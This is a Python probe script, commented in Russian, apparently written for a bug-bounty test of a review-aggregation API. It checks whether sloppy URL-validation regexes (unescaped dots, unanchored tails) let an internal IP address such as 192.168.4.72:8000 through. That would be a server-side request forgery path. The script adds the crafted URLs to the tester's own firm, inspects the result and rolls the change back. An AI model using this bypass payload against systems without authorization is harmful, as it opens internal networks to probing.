#!/usr/bin/env python3
# step20c_regex_bypass.py — Шаг 20.3: проверка гейта формата на «слабых» регэкспах.
#
# Из firm/patterns (публично) видно, что регэкспы написаны небрежно:
#   [1]  ^https:\/\/yandex.(ru|kz|by|com)\/maps\/org\/(.+?)\/(.+?)\/reviews   <- "yandex." — точка-джокер
#   [11] ^https:\/\/.+?.hostings.info.+?                                      <- ".\." — точки-джокеры, хвост не заякорен
#   [4]  ^https:\/\/(.+?\.)?zoon\.(ru|uz|kz|by|az)\/(.+?)\/(.+?)              <- хвост не заякорен
#
# Значит строка вида  https://192.168.4.72:8000/hostings.info  формально проходит [11]:
#   "https://" + ".+?"="192.168.4.72:8000" + "."="/" + "hostings" + "."="." + "info"
# Если сервер пропускает её -> гейт формата обходится, и парсер получает внутренний адрес.
#
# ВАЖНО: схема в регэкспе жёстко https. Внутренний сервис 192.168.4.72:8000 — HTTP,
# поэтому исходящий запрос упрётся в TLS-хендшейк. Тогда это BLIND (по разделу 4 — НЕ находка),
# и ценность проверки только в факте «гейт пропускает внутренний адрес» (hardening).
#
# План (своя фирма 96978):
#   B1 add-service?service=11 url=https://192.168.4.72:8000/hostings.info
#   B2 add-service?service=11 url=https://192.168.4.72:8000/xhostingsYinfo   (контроль той же дыры)
#   B3 firm/view: сохранилось? status/date_parse/count менялись (признак парсинга)?
#   B4 откат delete-service
#
# Usage: python3 _tools/step20c_regex_bypass.py

import json
import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step20c_regex_bypass.txt"
FIRM = 96978

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def services(token):
    r = S.get(f"{API}/firm/view?id={FIRM}", headers={"Authorization": f"Bearer {token}"}, timeout=45)
    time.sleep(3)
    try:
        return ((r.json() or {}).get("data") or {}).get("services") or {}
    except Exception:
        return {}


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]
    H = {"Authorization": f"Bearer {T1}"}

    log("=== STEP20.3: обход гейта формата (слабые регэкспы) ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log("")

    before = services(T1)
    log(f"baseline services: {sorted(before.keys())}")
    log("")

    cases = [
        (11, "https://192.168.4.72:8000/hostings.info", "pattern[11], точка-джокер, внутренний IP"),
        (11, "https://192.168.4.72:8000/xhostingsYinfo", "pattern[11], контроль той же дыры"),
    ]

    created = []
    for svc, url, why in cases:
        log(f"### B add-service?service={svc} url={url}")
        log(f"    зачем: {why}")
        r = S.post(f"{API}/firm/add-service", params={"id": FIRM}, headers=H,
                   json={"service": svc, "url": url}, timeout=90)
        log(f"    http={r.status_code} {r.text[:400]}")
        time.sleep(4)
        if r.status_code == 200:
            created.append(svc)
            svcs = services(T1)
            v = svcs.get(str(svc)) if isinstance(svcs, dict) else None
            if isinstance(v, dict):
                log("    СОХРАНЕНО: " + ", ".join(
                    f"{k}={v.get(k)!r}" for k in
                    ["service_id", "url", "url_private", "status", "date_parse", "count", "rating"]
                    if k in v))
            else:
                log("    записи услуги в firm/view не видно")
        log("")

    log("### откат")
    for svc in created:
        r = S.post(f"{API}/firm/delete-service", params={"id": FIRM}, headers=H,
                   json={"service": svc}, timeout=60)
        log(f"  delete-service {svc}: http={r.status_code} {r.text[:200]}")
        time.sleep(3)

    after = services(T1)
    log(f"  services после отката: {sorted(after.keys())}")
    for k, v in (after.items() if isinstance(after, dict) else []):
        if isinstance(v, dict):
            log(f"    [{k}] url={v.get('url')!r} status={v.get('status')!r} count={v.get('count')!r}")

    _l.close()


if __name__ == "__main__":
    main()
